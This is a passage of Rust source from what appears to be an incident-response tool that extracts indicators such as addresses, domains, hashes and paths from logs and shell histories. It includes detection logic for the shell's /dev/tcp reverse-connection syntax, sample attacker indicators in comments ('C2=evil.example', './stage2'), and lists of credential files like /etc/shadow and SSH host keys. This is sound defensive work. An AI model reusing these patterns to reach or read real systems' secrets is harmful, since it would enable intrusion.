        if let Some((scheme, rest)) = w.split_once("://") {
            if !rest.starts_with('/') {
                // "url=hxxps": the scheme is what stands last, and hxxp, h**p and fxp are http and ftp
                let s = scheme.rsplit(|c: char| !(c.is_ascii_alphanumeric() || "+-.*".contains(c))).next().unwrap_or("").to_ascii_lowercase();
                let t = s.replace(['x', '*'], "t");
                let known = ["http", "https", "ftp", "ftps"].contains(&t.as_str());
                let sure = how.sure || known && t != s;
                let s = if known { t } else if s.is_empty() { "http".into() } else { s };
                return self.host(rest, &s, How { scheme: true, sure, ..how });
            }
            w = rest; // file:///etc/x
        }
        // a shell's own way to connect: what stands there can only be a host and its port
        if let Some((host, port)) = ["/dev/tcp/", "/dev/udp/"].iter().find_map(|d| w.strip_prefix(d)?.split_once('/')) {
            if host.contains('$') {
                return self.leave(w, PATTERN);
            }
            return self.host(&if host.contains(':') { format!("[{host}]:{port}") } else { format!("{host}:{port}") }, "", How { sure: true, ..how });
        }
        if let Some(r) = ["~/", "$HOME/", "${HOME}/"].iter().find_map(|h| w.strip_prefix(h)) {
            return self.path(&format!("~/{}", r.split(':').next().unwrap_or(r)), how);
        }
        // 203.0.113.1-203.0.113.50, 203.0.113.1-50, 203.0.113.*
        let v4 = |a: &str| a.parse::<std::net::Ipv4Addr>().is_ok();
        let ends = w.split_once('-').filter(|(a, b)| v4(a) && (v4(b) || b.parse::<u8>().is_ok()));
        if let Some((a, b)) = ends.or_else(|| w.strip_suffix(".*").filter(|a| a.matches('.').count() == 2).map(|a| (a, ""))) {
            for ip in [a, b] {
                self.address(ip, how);
            }
            return self.leave(w, A_RANGE);
        }
        loop {
            // [2001:db8::9]:443, its first bracket gone
            if w.split_once(']').is_some_and(|(a, _)| a.trim_start_matches('[').parse::<std::net::Ipv6Addr>().is_ok()) {
                return self.host(&format!("[{}", w.trim_start_matches('[')), "", how);
            }
            if self.checksum(w) || self.address(w, how) {
                return;
            }
            if let Some(host) = w.strip_prefix("//") {
                return self.host(host, "", how);
            }
            // "payload.elf:9f86…"
            if let Some((front, sum)) = w.rsplit_once(':')
                && self.checksum(sum)
            {
                w = front;
                continue;
            }
            // PATH=/usr/bin:/opt/x/bin
            if w.starts_with('/')
                && let Some(i) = w.find(":/")
            {
                self.path(&w[..i], how);
                w = &w[i + 1..];
                continue;
            }
            if w.starts_with('/') {
                // "/etc/x.conf:12:text", as a search prints it: the line isn't part of the path
                let line = w.match_indices(':').find_map(|(i, _)| {
                    let rest = w[i + 1..].trim_start_matches(|c: char| c.is_ascii_digit());
                    (rest.len() < w.len() - i - 1 && (rest.is_empty() || rest.starts_with(':'))).then(|| (i, rest.trim_start_matches(':')))
                });
                self.path(line.map_or(w, |(i, _)| &w[..i]), how);
                match line {
                    Some((_, rest)) if !rest.is_empty() => w = rest,
                    _ => return,
                }
                continue;
            }
            // "C2=evil.example", "ip:203.0.113.9", "sha256:9f86…": what stands behind the label, which can be
            // a checksum itself ("098f…:drop.bin")
            match w.find([':', '=', '/', '?', '@']) {
                Some(i) if w[i..].starts_with('=') || w[i..].starts_with(':') && i > 0 && !w[..i].contains('.') => {
                    let label = &w[..i];
                    // (evil.example=203.0.113.9)
                    if !self.checksum(label) && label.contains('.') {
                        self.host(label, "", How { alone: false, only: false, ..how });
                    }
                    how.version |= is_one_of(VERSION, label);
                    how.named |= is_label(label);
                    // (a report shows the unit, and After=network.target is in everybody's)
                    how.alone &= !UNIT_KEYS.contains(&label);
                    w = &w[i + 1..];
                }
                // ./stage2, and tools/stage2.sh: no host is in front, and a name is at the end
                Some(i) if w[i..].starts_with('/') && !w[..i].trim_matches('.').contains('.') => {
                    let name = w.trim_end_matches('/').rsplit('/').next().unwrap_or("");
                    let here = w.starts_with('.');
                    if here && !name.contains('.') && name.len() > 3 {
                        self.add(Kind::Name, name);
                    } else if here || how.alone || how.sure {
                        self.name(name, How { alone: true, ..how });
                    } else if name.rsplit_once('.').is_some_and(|(_, e)| FILES.contains(&e)) {
                        self.leave(w, RELATIVE);
                    }
                    return;
                }
                _ => return self.host(w, "", how),
            }
        }
    }

    /// A checksum, by its length in hex.
    fn checksum(&mut self, w: &str) -> bool {
        if !matches!(w.len(), 32 | 40 | 56 | 64 | 96 | 128) || !w.bytes().all(|b| b.is_ascii_hexdigit()) || !w.bytes().any(|b| b.is_ascii_digit()) {
            return false;
        }
        let h = w.to_ascii_lowercase();
        let kind = match w.len() {
            32 => Kind::Md5,
            40 => Kind::Sha1,
            64 => Kind::Sha256,
            _ => {
                self.leave(h, OTHER_SUM);
                return true;
            }
        };
        // the checksum of nothing matches every empty file
        if ["d41d8cd98f00b204e9800998ecf8427e", "da39a3ee5e6b4b0d3255bfef95601890afd80709", "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"].contains(&h.as_str()) {
            self.leave(h, EMPTY);
        } else {
            self.add(kind, h);
        }
        true
    }

    /// An address or a network by itself.
    fn address(&mut self, w: &str, how: How) -> bool {
        if let Ok(ip) = w.parse::<IpAddr>() {
            // "C2:2001:db8::9" reads like an address too, and like one that nobody has
            if !given_out(ip)
                && let Some((_, rest)) = w.split_once(':')
                && rest.parse().is_ok_and(given_out)
            {
                return self.address(rest, how);
            }
            // "version 1.2.3.4", and "as 6.3.3.8 says": 10.0.0.5 can only be an address
            let small = matches!(ip, IpAddr::V4(a) if a.octets()[0] != 10 && a.octets().iter().all(|n| *n <= 20));
            if !how.sure && (how.version || small && !how.alone && !how.named) {
                self.leave(w, NUMBERS);
            } else {
                self.ip(ip);
            }
            return true;
        }
        let Some((Ok(ip), Ok(n))) = w.split_once('/').map(|(a, n)| (a.parse::<IpAddr>(), n.parse::<u8>())) else { return false };
        // (203.0.113.9/80 is an address with its port)
        if n > if ip.is_ipv4() { 32 } else { 128 } {
            return false;
        }
        let private = [([10, 0, 0, 0], 8), ([172, 16, 0, 0], 12), ([192, 168, 0, 0], 16)].iter().any(|(net, most)| n <= *most && in_network(ip, (IpAddr::from(*net), u32::from(*most))));
        // a network of everything finds everything
        if private || (n < if ip.is_ipv4() { 8 } else { 16 }) {
            self.leave(w, EVERY_ADDRESS);
        } else if self.someones(ip) {
            self.add(Kind::Network, w);
        }
        true
    }

    /// Whether an address is one machine's or network's. This machine's own, the ones of a link and of a
    /// group are left out; so is what only reads like an address (a::b, the eight pairs of a disk's name).
    fn someones(&mut self, ip: IpAddr) -> bool {
        let every = match ip {
            IpAddr::V4(a) => a.is_loopback() || a.is_link_local() || a.octets()[0] == 0 || a.octets()[0] >= 224,
            IpAddr::V6(a) => a.is_loopback() || a.is_unspecified() || a.is_multicast() || a.segments()[0] & 0xffc0 == 0xfe80,
        };
        if every || !given_out(ip) {
            self.leave(ip.to_string(), if every { EVERY_ADDRESS } else { NOBODY_S });
            return false;
        }
        true
    }

    fn ip(&mut self, ip: IpAddr) -> bool {
        let ip = ip.to_canonical();
        let one = self.someones(ip);
        if one {
            self.add(Kind::Ip, ip.to_string());
        }
        one
    }

    fn path(&mut self, w: &str, how: How) {
        let w = w.trim_end_matches('/');
        if w.is_empty() {
            return;
        }
        if w.contains(['*', '$', '%', '{', '?']) {
            self.leave(w, PATTERN);
        } else if on_every_system(w) {
            self.leave(w, EVERYWHERE);
        } else if !how.alone && !how.sure && w.starts_with('/') && (w.matches('/').count() < 2 || w.len() < 6) {
            // (/S and /gate.php in a sentence)
            self.leave(w, SHORT);
        } else {
            self.add(Kind::Path, w);
        }
    }

    /// HOST, HOST:PORT, HOST/path and all of it: the host or address, and the whole where it says more.
    fn host(&mut self, s: &str, scheme: &str, how: How) {
        // (a mark behind # is a place in a page: README.md#install)
        let (auth, path) = s.split_at(s.find(['/', '?', '#']).unwrap_or(s.len()));
        let (account, h) = auth.rsplit_once('@').map_or((false, auth), |(_, h)| (true, h));
        let (h, port) = match h.trim_start_matches('[').split_once(']') {
            Some((a, p)) => (a, p.trim_start_matches(':')),
            // (evil.example:443:tcp, and not 2001:db8::9)
            None if h.split_once(':').is_some_and(|(a, p)| a.contains('.') || !p.contains(':')) => h.split_once(':').map_or((h, ""), |(h, p)| (h, p.split(':').next().unwrap_or(p))),
            None => (h, ""),
        };
        let ip = h.parse::<IpAddr>();
        // main.rs:compile isn't a host with its port; after a scheme it is one, whatever stands for the port
        let odd = !port.is_empty() && !how.scheme && !how.sure && ip.is_err() && !SERVICES.contains(&port) && !port.split('-').all(|p| p.parse::<u16>().is_ok());
        let how = How { port: !port.is_empty() && !odd, odd, path: path.len() > 1 && !path.starts_with('#') && !matches!(path, "/tcp" | "/udp"), ..how };
        let someones = match ip {
            Ok(ip) => self.ip(ip),
            // sshd@evil.service is a unit, somebody@evil.example a mail address, root@evil.example a login
            Err(_) if account && !how.scheme && !how.sure => {
                let end = h.rsplit_once('.').map_or(String::new(), |(_, e)| e.to_ascii_lowercase());
                match () {
                    () if UNITS.contains(&end.as_str()) && how.alone => self.add(Kind::Name, s),
                    () if UNITS.contains(&end.as_str()) => self.leave(s, A_UNIT),
                    () if is_top(&end) => self.leave(s, A_MAIL),
                    () => {}
                }
                false
            }
            Err(_) => self.name(h, how),
        };
        if someones && how.scheme {
            self.add(Kind::Url, format!("{scheme}://{s}"));
        } else if someones && how.path && !account {
            self.add(Kind::Url, s);
        }
    }

    /// A name with dots in it: a file, a site or neither. True for a site, and one that everybody uses if a
    /// path says where on it.
    fn name(&mut self, h: &str, how: How) -> bool {
        let h = h.trim_end_matches('.');
        let d = h.to_lowercase();
        let (Some((stem, end)), Some((_, end_as_written))) = (d.rsplit_once('.'), h.rsplit_once('.')) else { return false };
        // by itself, or as "main.py:12"
        let bare = !how.scheme && !how.path;
        let top = is_top(end);
        let letters = |s: &str| s.contains(|c: char| c.is_ascii_alphabetic());
        if bare && h.bytes().all(|b| b.is_ascii_alphanumeric() || b"._-+".contains(&b)) && stem.contains(|c: char| c.is_ascii_alphanumeric()) {
            // libevil.so.3 is a library, whatever its version
            let file = d.find(".so.").filter(|i| d[i + 4..].bytes().all(|b| b.is_ascii_digit() || b == b'.')).map_or(d.as_str(), |i| &d[..i + 3]);
            let end = file.rsplit('.').next().unwrap_or("");
            // (openssh-server-8.7p1-38.el9.x86_64: a package's version starts with a number)
            let package = ["x86_64", "aarch64", "i686"].contains(&end) && stem.rsplit('-').nth(1).is_some_and(|v| v.starts_with(|c: char| c.is_ascii_digit()));
            // why its name says nothing in a text, if it is one of those
            let ordinary = match () {
                () if COMMON_FILES.contains(&file) => Some(MANY_HAVE_IT),
                () if UNITS.contains(&end) => Some(A_UNIT),
                () if PAPERS.contains(&end) || package => Some(A_PAPER),
                () => None,
            };
            let taken = match ordinary {
                Some(MANY_HAVE_IT) => how.sure || how.only,
                Some(_) => how.sure || how.alone || how.named && top,
                None => FILES.contains(&end) || (how.alone || how.file) && !top && letters(stem) && letters(end) && end.bytes().all(|b| b.is_ascii_alphanumeric()),
            };
            if taken {
                self.add(Kind::Name, h);
                // evil[.]sh can be a site as well
                if !(how.sure || how.named) || !top {
                    return false;
                }
            } else if let Some(why) = ordinary {
                self.leave(h, why);
                return false;
            } else if how.meant && !top && letters(stem) && letters(end) {
                self.leave(h, MAYBE_A_FILE);
                return false;
            }
        }
        // (.evil.example: it and all below it)
        let d = d.trim_start_matches('.').to_string();
        let labels: Vec<&str> = d.split('.').collect();
        let good = d.len() <= 253 && labels.len() > 1 && labels.iter().all(|l| !l.is_empty() && l.len() <= 63 && !l.starts_with('-') && !l.ends_with('-') && l.chars().all(|c| c.is_alphanumeric() || c == '-' || c == '_'));
        if !good || end.chars().count() < 2 || !(end.chars().all(char::is_alphabetic) || end.starts_with("xn--")) {
            return false;
        }
        let by_itself = how.alone || how.named || how.port;
        if !d.is_ascii() {
            let taken = how.sure || how.scheme || by_itself;
            if taken || top {
                self.leave(h, NOT_ASCII);
            }
            if taken {
                self.add(Kind::Domain, d);
            }
            return taken;
        }
        if !how.sure && !how.scheme && (!top || COMMON_FILES.contains(&d.as_str())) {
            return false;
        }
        if !how.sure && bare {
            // e.g, the start of a sentence after a full stop without a space, org.freedesktop.login, and the
            // parts of a program
            let mixed = end_as_written.contains(char::is_uppercase) && end_as_written.contains(char::is_lowercase);
            let turned = TURNED.contains(&labels[0]) && (labels.len() > 2 || labels[0].starts_with('j'));
            let word = labels[0] != "www" && end.len() > 2 && !TOP_IN_TEXT.contains(&end) && !TOP_ELSEWHERE.contains(&end);
            if how.odd || !by_itself && (labels.len() == 2 && labels[0].len() < 2 || mixed || NO_SITES.contains(&d.as_str()) || turned || word) {
                self.leave(d, MAYBE_A_SITE);
                return false;
            }
        }
        let below = |v: &[&str]| v.iter().any(|s| d == *s || d.strip_suffix(s).is_some_and(|r| r.ends_with('.')));
        if !how.sure && !how.only && below(REFERENCES) {
            self.leave(d, A_REFERENCE);
            return false;
        }
        if (how.path || !how.only) && SHARED.contains(&d.trim_start_matches("www.")) {
            if !how.path {
                self.leave(d, EVERYBODY_USES_IT);
            }
            return how.path;
        }
        self.add(Kind::Domain, d);
        true
    }
}

/// A path that is on every system, or on so many that it says nothing: the directories, what the kernel
/// makes, the accounts, the shells and the tools, and the files each home and each log directory has.
fn on_every_system(p: &str) -> bool {
    const DIRECTORIES: &[&str] = &[
        "/", "/bin", "/boot", "/dev", "/etc", "/home", "/lib", "/lib64", "/media", "/mnt", "/opt", "/proc", "/root", "/run", "/sbin", "/srv", "/sys", "/tmp", "/usr", "/var",
        "/usr/bin", "/usr/sbin", "/usr/lib", "/usr/lib64", "/usr/libexec", "/usr/include", "/usr/share", "/usr/share/doc", "/usr/src", "/usr/local", "/usr/local/bin", "/usr/local/sbin", "/usr/local/lib", "/usr/local/etc", "/usr/local/share", "/lib/modules", "/usr/lib/modules", "/var/log", "/var/log/journal", "/var/log/audit", "/var/tmp", "/var/lib", "/var/run", "/var/spool", "/var/spool/cron", "/var/cache", "/var/mail", "/var/www", "/var/www/html", "/run/user", "/run/systemd", "/dev/shm",
        "/etc/apt", "/etc/cron.d", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly", "/etc/default", "/etc/init.d", "/etc/ld.so.conf.d", "/etc/modprobe.d", "/etc/pam.d", "/etc/profile.d", "/etc/skel", "/etc/ssh", "/etc/ssl", "/etc/sudoers.d", "/etc/sysctl.d", "/etc/systemd", "/etc/systemd/system", "/etc/udev/rules.d", "/lib/systemd/system", "/usr/lib/systemd/system", "/root/.ssh",
        "/tmp/.X11-unix", "/tmp/.ICE-unix", "/tmp/.XIM-unix", "/tmp/.font-unix", "/tmp/.Test-unix", "/var/log/apt", "/var/log/nginx", "/var/log/apache2", "/var/log/httpd",
    ];
    const THESE: &[&str] = &[
        "/etc/passwd", "/etc/shadow", "/etc/group", "/etc/gshadow", "/etc/hosts", "/etc/hostname", "/etc/resolv.conf", "/etc/nsswitch.conf", "/etc/fstab", "/etc/mtab", "/etc/crontab", "/etc/sudoers", "/etc/profile", "/etc/environment", "/etc/machine-id", "/etc/localtime", "/etc/os-release", "/etc/issue", "/etc/motd", "/etc/shells", "/etc/services", "/etc/login.defs", "/etc/ld.so.conf", "/etc/ld.so.cache", "/etc/bashrc", "/etc/bash.bashrc", "/etc/sysctl.conf", "/etc/ssh/sshd_config", "/etc/ssh/ssh_config",
        "/etc/passwd-", "/etc/shadow-", "/etc/group-", "/etc/gshadow-", "/etc/subuid", "/etc/subgid", "/etc/hosts.allow", "/etc/hosts.deny", "/etc/timezone", "/etc/modules", "/etc/rc.local", "/etc/rc.d/rc.local", "/etc/apt/sources.list", "/etc/ssh/ssh_host_rsa_key", "/etc/ssh/ssh_host_ecdsa_key", "/etc/ssh/ssh_host_ed25519_key",
        "/etc/pam.d/common-auth", "/etc/pam.d/common-account", "/etc/pam.d/common-password", "/etc/pam.d/common-session", "/etc/pam.d/system-auth", "/etc/pam.d/password-auth", "/etc/pam.d/sshd", "/etc/pam.d/login", "/etc/pam.d/su", "/etc/pam.d/sudo",
        "/var/log/faillog", "/var/log/maillog", "/var/log/mail.log", "/var/log/boot.log", "/var/log/dpkg.log", "/var/log/dnf.log", "/var/log/yum.log", "/var/log/apt/history.log", "/var/log/apt/term.log", "/var/log/audit/audit.log", "/var/log/nginx/access.log", "/var/log/nginx/error.log", "/var/log/apache2/access.log", "/var/log/apache2/error.log", "/var/log/httpd/access_log", "/var/log/httpd/error_log", "/run/sshd.pid", "/var/run/sshd.pid", "/run/crond.pid", "/var/run/crond.pid",
        "/var/log/syslog", "/var/log/messages", "/var/log/auth.log", "/var/log/secure", "/var/log/wtmp", "/var/log/btmp", "/var/log/lastlog", "/var/log/kern.log", "/var/log/cron", "/var/log/dmesg", "/var/run/utmp", "/run/utmp", "/var/run/docker.sock", "/run/docker.sock",
    ];
    const DEVICES: &[&str] = &["null", "zero", "full", "random", "urandom", "console", "stdin", "stdout", "stderr", "fd", "ptmx", "pts", "tcp", "udp", "mem", "kmem", "kmsg", "log", "mapper", "disk", "net", "fuse", "kvm", "input", "cdrom", "watchdog"];
    const PROGRAMS: &[&str] = &["env", "zsh", "cat", "cp", "mv", "rm", "chmod", "chown", "touch", "mkdir", "grep", "sed", "awk", "tar", "gzip", "base64", "id", "whoami", "uname", "hostname", "python", "python3", "perl", "curl", "wget", "nc", "openssl", "useradd", "usermod", "nohup", "sleep", "true", "false"];
    const IN_HOMES: &[&str] = &[".bashrc", ".bash_profile", ".bash_history", ".bash_logout", ".profile", ".zshrc", ".zsh_history", ".ssh", ".ssh/authorized_keys", ".ssh/known_hosts", ".ssh/config", ".cache", ".config", ".config/autostart", ".config/systemd", ".config/systemd/user", ".local", ".local/bin", ".local/share"];
    if DIRECTORIES.contains(&p) || THESE.contains(&p) || p.starts_with("/proc/") || p.starts_with("/sys/") {
        return true;
    }
    if let Some(d) = p.strip_prefix("/dev/").and_then(|r| r.split('/').next()) {
        // sda1, ttyS0, loop7
        return DEVICES.contains(&d) || d.len() < 10 && ["tty", "sd", "vd", "xvd", "nvme", "loop", "dm-"].iter().any(|s| d.starts_with(s));
    }
    if let Some(n) = ["/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/"].iter().find_map(|d| p.strip_prefix(d)) {
        return PROGRAMS.contains(&n) || crate::sys::pkgverify::TOOLS.contains(&n);
    }
    let home = p.strip_prefix("/root/").or_else(|| p.strip_prefix("~/")).or_else(|| p.strip_prefix("/home/")?.split_once('/').map(|(_, r)| r));
    home.is_some_and(|r| IN_HOMES.contains(&r))
}

/// The file names among the indicators that a package gives to one of its files here: (name in lower case,
/// the package). Such a name stands in texts for the package's own reasons.
fn names_of_packages(ctx: &Ctx, list: &BTreeSet<Indicator>) -> HashMap<String, String> {
    let names: HashSet<String> = list.iter().filter(|i| i.kind == Kind::Name).map(|i| i.value.to_ascii_lowercase()).collect();
    if names.is_empty() {
        return HashMap::new();
    }
    let theirs = ctx.owners().into_iter().flatten().map(|(path, pkg)| (path.rsplit('/').next().unwrap_or("").to_ascii_lowercase(), pkg));
    theirs.filter(|(name, _)| names.contains(name)).map(|(name, pkg)| (name, sanitize(pkg))).collect()
}

/// The package that installed what is at PATH, by any of the names it goes by: /usr/sbin/visudo is on record as
/// /usr/bin/visudo where the one directory is a link to the other. A link that somebody put beside the
/// package's file isn't the package's.
fn package_of(ctx: &Ctx, path: &str) -> Option<String> {
    let db = ctx.owners()?;
    super::file::names_of(&ctx.root, path).iter().find_map(|n| db.get(n)).map(|p| sanitize(p))
}

// ------------------------------------------------------------------------------- is it in a line

/// An address, and how many bits of it name the network.
type Network = (IpAddr, u32);

/// "203.0.113.0/24" as a network.
fn network(net: &str) -> Option<Network> {
    let (a, n) = net.split_once('/')?;
    Some((a.parse().ok()?, n.parse().ok()?))
}

/// Whether an address is one that somebody can have: 2000::/3 is what is given out, fc00::/7 what networks use
/// inside. The rest of IPv6 only reads like one.
fn given_out(ip: IpAddr) -> bool {
    match ip { IpAddr::V4(_) => true, IpAddr::V6(a) => a.to_ipv4_mapped().is_some() || a.segments()[0] >> 13 == 1 || a.segments()[0] >> 9 == 0x7e }
}

/// Whether `ip` is in a network.
fn in_network(ip: IpAddr, net: Network) -> bool {
    match (ip, net) {
        (IpAddr::V4(x), (IpAddr::V4(a), n)) if n <= 32 => n == 0 || u32::from(x) >> (32 - n) == u32::from(a) >> (32 - n),
        (IpAddr::V6(x), (IpAddr::V6(a), n)) if n <= 128 => n == 0 || u128::from(x) >> (128 - n) == u128::from(a) >> (128 - n),
        _ => false,
    }
}

/// Whether what stands in front of a word ends in an escape, as web logs write a character: %2F, \x22. Its last
/// letter isn't the first one of the word.
fn escaped(before: &[u8]) -> bool {
    let hex = |b: &[u8]| b.iter().all(u8::is_ascii_hexdigit);
    before.last_chunk::<3>().is_some_and(|b| b[0] == b'%' && hex(&b[1..])) || before.last_chunk::<4>().is_some_and(|b| b.starts_with(b"\\x") && hex(&b[2..]))
}

/// A line without what tells a terminal something: a colour (ESC [32m), a deleted line (ESC [K), another font
/// (ESC ( B). The last letter of each would be the first of the word behind it.
fn without_sequences(l: &str) -> Cow<'_, str> {
    if !l.contains('\x1b') {
        return l.into();
    }
    let mut parts = l.split('\x1b');
    let mut out = parts.next().unwrap_or("").to_string();
    for p in parts {
        let (rest, first) = p.strip_prefix('[').map_or((p, '0'), |p| (p.trim_start_matches(|c| ('0'..='?').contains(&c)), '@'));
        let mut rest = rest.trim_start_matches(|c| (' '..='/').contains(&c)).chars();
        out.push_str(if rest.next().is_some_and(|c| (first..='~').contains(&c)) { rest.as_str() } else { p });
    }
    out.into()
}

/// The addresses in a line, for comparing with networks and whole addresses (203.0.113.9 isn't in
/// 203.0.113.99). What stands before one can be made of the same letters ("src:203.0.113.9:443" is
/// c:203.0.113.9:443 here), so every part between colons is tried; an IPv4 address written as IPv6
/// (::ffff:203.0.113.9) is the IPv4 address.
fn addresses(l: &str) -> Vec<IpAddr> {
    let mut out: Vec<IpAddr> = Vec::new();
    let mut l = Cow::from(l);
    if l.contains(['%', '\\']) {
        // (%2F203.0.113.9)
        let mut b = l.as_bytes().to_vec();
        for i in 3..=b.len() {
            if escaped(&b[..i]) {
                b[i - 3..i].fill(b' ');
            }
        }
        l = String::from_utf8_lossy(&b).into_owned().into();
    }
    for w in l.split(|c: char| !(c.is_ascii_hexdigit() || c == '.' || c == ':')).filter(|w| w.len() > 2 && (w.contains('.') || w.matches(':').count() > 1)) {
        let w = w.trim_matches('.');
        let mut take = |t: &str| {
            if let Ok(ip) = t.parse::<IpAddr>().map(|ip| ip.to_canonical())
                && out.last() != Some(&ip)
            {
                out.push(ip);
            }
        };
        take(w);
        if !w.contains(':') {
            continue;
        }
        w.split(':').filter(|p| p.contains('.')).for_each(|p| take(p.trim_matches('.')));
        // (the longest an address and what surrounds it can be, so that a line of colons costs nothing)
        if w.len() <= 64 {
            let end = if w.ends_with("::") { w } else { w.trim_end_matches(':') };
            take(end);
            end.match_indices(':').for_each(|(i, _)| take(&end[i + 1..]));
            take(end.trim_start_matches(':'));
        }
    }
    out
}

/// What is shown of a line in a file that holds passwords only, such as .netrc.
const NAMED: &str = "a line that names it (the file holds passwords)";

/// A line as it is shown: its start, without control characters, and without the passwords in it, those of
/// a database's language included (`sql`: a console's history, which holds nothing else).
pub(super) fn told(l: &str, sql: bool) -> String {
    // (a password that is cut in the middle isn't told by its end any more, so the cut comes last)
    let l = sanitize(&l.chars().take(16_384).collect::<String>());
    let clean = crate::report::process::line_without_secrets;
    let l = match l.split_once(" ; COMMAND=") {
        _ if sql => super::history::sql_without_secrets(&l),
        // sudo's log has quotes of its own. (Where a journal was written to JSON, that has a backslash before each as well)
        Some((front, command)) if front.contains('"') => format!("{} ; COMMAND={}", clean(front), crate::report::process::typed_without_secrets("fish", command)),
        Some((front, command)) => format!("{} ; COMMAND={}", clean(front), crate::report::process::logged_without_secrets(command)),
        // (a long one goes on in a second message: `bob : (command continued) ...`, and sudo-rs's `[...]  ...`)
        None => match [" : (command continued) ", "sudo: [...] "].iter().find_map(|m| l.find(m).map(|i| i + m.len())).filter(|i| !l[..*i].contains('"')).or(l.starts_with("[...] ").then_some("[...] ".len())) {
            Some(i) => format!("{}{}", clean(&l[..i]), crate::report::process::continued_without_secrets(&l[i..])),
            None => clean(&l),
        },
    };
    l.chars().take(4096).collect()
}

/// How many of a shell history's lines, from the first, are a search like this one: a command `investigate
/// sweep`, with the list it was given between quotes or behind << up to its end. 0: none. The list in them is
/// no find; neither is it where a shell wrote it to a file from between the same marks. `fuel` is how many
/// lines may still be read to find such an end.
fn own_search(lines: &[&str], source: &str, fuel: &mut usize) -> usize {
    let l = lines[0];
    let mut until = |end: &dyn Fn(&str) -> bool| {
        let ahead = &lines[1..lines.len().min(1 + *fuel)];
        let at = ahead.iter().position(|x| end(x));
        *fuel -= at.map_or(ahead.len(), |n| n + 1);
        at
    };
    let sweeps = l.match_indices("investigate ").any(|(i, w)| l[i + w.len()..].trim_start().starts_with("sweep"));
    if let Some((_, mark)) = l.split_once("<<").filter(|(_, m)| !m.starts_with('<')) {
        let mark = mark.trim_start_matches('-').trim_start().split([' ', ';', '|', '>', ')']).next().unwrap_or("").trim_matches(['\'', '"', '\\']);
        // (zsh ends each line of one command with a backslash)
        if !mark.is_empty()
            && let Some(n) = until(&|x| x.trim_end_matches('\\').trim() == mark)
            && (sweeps || !source.is_empty() && lines[1..=n].iter().map(|x| x.trim_end_matches('\\').trim()).filter(|x| !x.is_empty()).eq(source.lines().map(str::trim).filter(|x| !x.is_empty())))
        {
            return n + 2;
        }
    }
    if !sweeps {
        return 0;
    }
    let open = ['\'', '"'].into_iter().find(|q| l.matches(*q).count() % 2 == 1);
    open.and_then(|q| until(&|x| x.matches(q).count() % 2 == 1)).map_or(1, |n| n + 2)
}

/// Whether a log's line is the note of a search like this one, by one of the two that write down commands:
/// sudo and the kernel's audit. The same words count nowhere else, as anybody can bring them into a log, with
/// the name of an account or of a page, to keep an address out of the answer.
fn logged_search(l: &str) -> bool {
    // "Dec 24 10:00:00 web01 sudo[812]:       al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/ctrlpanel investigate sweep …"
    let by = l.split(": ").next().and_then(|t| t.rsplit(' ').next()).unwrap_or("");
    let sudo = by == "sudo" || by.starts_with("sudo[");
    sudo && l.split_once("COMMAND=").and_then(|(_, c)| c.split_once(" investigate sweep")).is_some_and(|(p, _)| p.ends_with("/ctrlpanel") && !p.contains(' '))
        || l.starts_with("type=EXECVE ") && l.contains("a1=\"investigate\" a2=\"sweep\"")
}

/// One text to look for, in lower case, as bytes.
struct Needle {
    text: Vec<u8>,
    /// Where the four bytes are that it is found by.
    from: usize,
    /// Which indicator it is.
    of: usize,
}

/// The indicators that are looked for in text. A list of thousands takes hardly longer than one, whatever a
/// line holds: each is found by four of its bytes, and the addresses in a line by a table.
struct Texts {
    list: Vec<Indicator>,
    /// By those four bytes. The ones that the fewest others have are taken, as many start alike (http://,
    /// www., 203.).
    by: Vec<Vec<Needle>>,
    /// A bit for each of them that has any: small enough to stay next to the processor, for all the bytes of
    /// a text that are nothing.
    some: [u64; 1024],
    /// Only every so many-th place of a text is looked at: of a few long ones each is known by as many of its
    /// fours, one of which then stands at such a place.
    step: usize,
    ips: HashMap<IpAddr, usize>,
    networks: Vec<(Network, usize)>,
    /// One of them has no four bytes that always stand in it (10.64.0.0/10): only reading the lines says.
    any: bool,
    /// The homes of this machine.
    homes: Vec<String>,
}

/// Four bytes, upper and lower case taken alike, as a number below 65536.
fn key(four: &[u8]) -> usize {
    let n = four.first_chunk().map_or(0, |b| u32::from_le_bytes(*b));
    ((n | 0x2020_2020).wrapping_mul(0x9e37_79b1) >> 16) as usize
}

impl Texts {
    fn of(list: Vec<Indicator>, homes: Vec<String>) -> Texts {
        let mut t = Texts { list, by: Vec::new(), some: [0; 1024], step: 1, ips: HashMap::new(), networks: Vec::new(), any: false, homes };
        t.by.resize_with(1 << 16, Vec::new);
        let mut needles = Vec::new();
        for (of, i) in t.list.iter().enumerate() {
            // (~/x/y stands in a text as /home/al/x/y, $HOME/x/y and so on: what is in front is looked at then)
            let mut text = i.value.strip_prefix('~').unwrap_or(&i.value).to_ascii_lowercase();
            let ip = i.value.parse::<IpAddr>().ok().filter(|_| i.kind == Kind::Ip);
            t.ips.extend(ip.map(|a| (a, of)));
            if let Some((a, n)) = ip.filter(IpAddr::is_ipv6).map(|a| (a, 128)).or_else(|| network(&i.value).filter(|_| i.kind == Kind::Network)) {
                t.networks.extend((i.kind == Kind::Network).then_some(((a, n), of)));
                // these can be written in many ways, but all start alike
                text = match a {
                    IpAddr::V4(a) => a.octets().iter().take((n / 8).min(3) as usize).map(|o| format!("{o}.")).collect(),
                    IpAddr::V6(a) => format!("{:x}:", a.segments()[0]),
                };
            }
            if text.len() < 4 { t.any = true } else { needles.push((text.into_bytes(), of)) }
        }
        if needles.len() < 1000 {
            t.step = needles.iter().map(|(n, _)| n.len() - 3).min().unwrap_or(1).min(8);
        }
        for (text, of) in needles {
            let mut fours: Vec<(usize, usize)> = text.windows(4).map(key).enumerate().collect();
            if t.step == 1 {
                fours.sort_by_key(|(_, k)| t.by[*k].len());
            }
            for (from, k) in fours.into_iter().take(t.step) {
                t.some[k / 64] |= 1 << (k % 64);
                t.by[k].push(Needle { text: text.clone(), from, of });
            }
        }
        t
    }

    /// Among them are addresses or networks.
    fn nets(&self) -> bool {
        !self.ips.is_empty() || !self.networks.is_empty()
    }

    /// Where `hay` holds one: (which, from, to).
    fn all_in<'a>(&'a self, hay: &'a [u8]) -> impl Iterator<Item = (usize, usize, usize)> + 'a {
        hay.windows(4).enumerate().step_by(self.step).map(|(at, w)| (at, key(w))).filter(|(_, k)| self.some[k / 64] >> (k % 64) & 1 == 1).flat_map(move |(at, k)| {
